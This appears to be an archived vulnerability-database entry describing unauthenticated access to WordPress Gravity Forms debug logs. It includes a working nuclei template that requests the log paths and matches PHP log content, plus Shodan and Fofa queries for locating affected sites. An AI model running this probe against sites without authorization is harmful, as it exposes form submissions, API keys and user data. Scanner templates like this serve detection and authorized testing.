---
title: 'wp-gravity-forms-log-disclosure: WordPress Gravity Forms - Log File Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Gravity Forms
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wp-gravity-forms-log-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/VsMz_BslOmbMcuZF0AHq4Fe_pvf9qt9La5T2-0l4ugqQOPZuDGCGLhF1HXfRz3jTr829h-aUrYxc6sWNIo5CmEI74RuQ-xIw05HL_KU1Z07hJlzengfOgA8
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-gravity-forms-log-file-disclosure_28648
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/178ee482b84be3020df0be21c8ab3b087216f1e7
- https://docs.gravityforms.com/logging-and-debugging/
---

# wp-gravity-forms-log-disclosure: WordPress Gravity Forms - Log File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VsMz_BslOmbMcuZF0AHq4Fe_pvf9qt9La5T2-0l4ugqQOPZuDGCGLhF1HXfRz3jTr829h-aUrYxc6sWNIo5CmEI74RuQ-xIw05HL_KU1Z07hJlzengfOgA8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Gravity Forms
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

The Gravity Forms plugin for WordPress stores log files that may be accessible without authentication. When logging is enabled, debug and error logs are created in the wp-content/uploads/gravity_forms/logs/ directory. These logs can contain sensitive information including form submission data, file paths, database queries, PHP errors, API keys, and user information.

## PoC

```yaml
id: wp-gravity-forms-log-disclosure

info:
  name: WordPress Gravity Forms - Log File Disclosure
  author: ritikchaddha
  severity: low
  description: |
    The Gravity Forms plugin for WordPress stores log files that may be accessible without authentication. When logging is enabled, debug and error logs are created in the wp-content/uploads/gravity_forms/logs/ directory. These logs can contain sensitive information including form submission data, file paths, database queries, PHP errors, API keys, and user information.
  metadata:
    max-request: 2
    verified: true
    shodan-query: html:"/wp-content/plugins/gravityforms"
    fofa-query: body="/wp-content/plugins/gravityforms"
  tags: wordpress,wp,wp-plugin,gravityforms,log,disclosure,exposure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/gravityforms/debug.log"
      - "{{BaseURL}}/wp-content/plugins/gravityforms/tmp/debug.log"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'regex("[[0-9]{2}-[a-zA-Z]{3}-[0-9]{4} [0-9]{2}:[0-9]{2}:[0-9]{2} [A-Z]{3}] PHP", body)'
          - 'contains_any(body, "PHP Warning:", "PHP Notice:", "Undefined array", "Undefined variable")'
        condition: and
# digest: 490a004630440220736f38cc28d3a5de8364e680b33334df31ca1a16e39dbc895c95d0ce39f2c3a302202671fc3571ac4b5420999460efc9cfdd320d08a0024c72071ca5a1aad31359a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-gravity-forms-log-disclosure-wordpress-gravity-forms-log-file-disclosure.yaml`](../../pocs/2026/2026_wp-gravity-forms-log-disclosure-wordpress-gravity-forms-log-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wp-gravity-forms-log-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-gravity-forms-log-file-disclosure_28648
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/178ee482b84be3020df0be21c8ab3b087216f1e7
- https://docs.gravityforms.com/logging-and-debugging/
